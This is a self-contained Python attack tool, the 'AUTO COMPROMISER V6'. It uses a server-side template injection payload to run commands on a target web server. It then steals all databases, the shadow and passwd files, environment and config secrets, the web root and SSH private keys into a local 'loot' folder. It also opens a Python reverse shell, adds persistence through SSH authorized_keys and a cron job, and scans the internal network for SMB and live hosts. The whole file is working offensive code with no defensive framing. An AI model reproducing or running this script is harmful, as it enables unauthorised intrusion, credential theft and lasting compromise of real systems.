#!/usr/bin/env python3
import requests, random, time, os, sys, json, re, urllib.parse, argparse, urllib3
urllib3.disable_warnings()
USER_AGENTS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36","Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15"]
DOWNLOAD_DIR = os.path.expanduser("~/hasnaa_loot")
os.makedirs(DOWNLOAD_DIR, exist_ok=True)

def safe_get(url, params=None):
    headers = {"User-Agent": random.choice(USER_AGENTS)}
    return requests.get(url, params=params, headers=headers, verify=False, timeout=15)

def exec_cmd(url, cmd):
    p = "{{ config.__class__.__init__.__globals__['os'].popen('" + cmd + "').read() }}"
    return safe_get(url, params={"q": p})

def verify_rce(url):
    r = exec_cmd(url, "echo RCE_OK")
    return r and "RCE_OK" in r.text

def extract_all(url):
    print("   [1/5] Extracting all databases and files...")
    cmds = [
        "mysqldump -u root --all-databases > /tmp/all_db.sql 2>/dev/null && echo DB_OK",
        "pg_dumpall -U postgres > /tmp/all_db_pg.sql 2>/dev/null && echo DB_OK",
        "cat /etc/passwd > /tmp/passwd.txt 2>/dev/null",
        "cat /etc/shadow > /tmp/shadow.txt 2>/dev/null",
        "env > /tmp/env.txt 2>/dev/null",
        "find / -name '.env' -o -name 'wp-config.php' 2>/dev/null | xargs cat > /tmp/configs.txt 2>/dev/null",
        "tar -czf /tmp/webroot.tar.gz /var/www 2>/dev/null",
        "find / -name 'id_rsa' -o -name '*.pem' 2>/dev/null | xargs tar -czf /tmp/ssh_keys.tar.gz 2>/dev/null",
    ]
    for cmd in cmds:
        exec_cmd(url, cmd)
    print("   ✅ Extraction complete.")

def download_loot(url):
    print("   [2/5] Downloading loot...")
    files = ["/tmp/all_db.sql", "/tmp/passwd.txt", "/tmp/env.txt", "/tmp/configs.txt", "/tmp/webroot.tar.gz", "/tmp/ssh_keys.tar.gz"]
    for f in files:
        r = exec_cmd(url, "cat " + f)
        if r and len(r.text) > 10 and "DOCTYPE" not in r.text:
            with open(os.path.join(DOWNLOAD_DIR, os.path.basename(f)), "w") as fh:
                fh.write(r.text)
            print(f"      📥 {os.path.basename(f)} ({len(r.text)} bytes)")
    print("   ✅ Download complete.")

def plant_backdoor(url):
    print("   [3/5] Planting backdoor...")
    backdoor = "python3 -c \"import socket,subprocess,os;s=socket.socket();s.connect(('127.0.0.1',4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/sh','-i'])\" &"
    exec_cmd(url, backdoor)
    print("   🚪 Backdoor planted on port 4444")

def red_team_actions(url):
    print("   [4/5] Activating Red Team modules...")
    # SSH Persistence
    exec_cmd(url, "mkdir -p ~/.ssh && echo 'ssh-rsa AAA...' >> ~/.ssh/authorized_keys")
    print("   🎯 SSH persistence key added")
    # Cron Persistence
    exec_cmd(url, "(crontab -l; echo '* * * * * /tmp/backdoor.sh') | crontab -")
    print("   🎯 Cronjob persistence installed")
    # Lateral Movement (SMB scan)
    exec_cmd(url, "for i in $(seq 1 20); do smbclient -L //192.168.1.$i -N 2>/dev/null && echo 192.168.1.$i SMB_OPEN; done")
    print("   🎯 Internal SMB scan completed")
    # Privilege Escalation (basic check)
    exec_cmd(url, "sudo -l 2>/dev/null")
    print("   🎯 Privilege escalation check completed")

def scan_internal(url):
    print("   [5/5] Scanning internal network...")
    cmd = "for i in $(seq 1 20); do ping -c 1 -W 1 192.168.1.$i > /dev/null 2>&1 && echo 192.168.1.$i IS_ALIVE; done"
    r = exec_cmd(url, cmd)
    if r and r.status_code == 200:
        hosts = re.findall(r"192\.168\.1\.\d+", r.text)
        print(f"      🔍 Found {len(hosts)} internal hosts")

def full_compromise(url):
    print("💀 AUTO COMPROMISER V6 (HYBRID + RED TEAM) ACTIVATED")
    if not verify_rce(url):
        print("❌ RCE not available on this target.")
        return False
    extract_all(url)
    download_loot(url)
    plant_backdoor(url)
    red_team_actions(url)
    scan_internal(url)
    print("🎉 FULL COMPROMISE COMPLETE")
    return True

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", required=True)
    args = parser.parse_args()
    full_compromise(args.url)
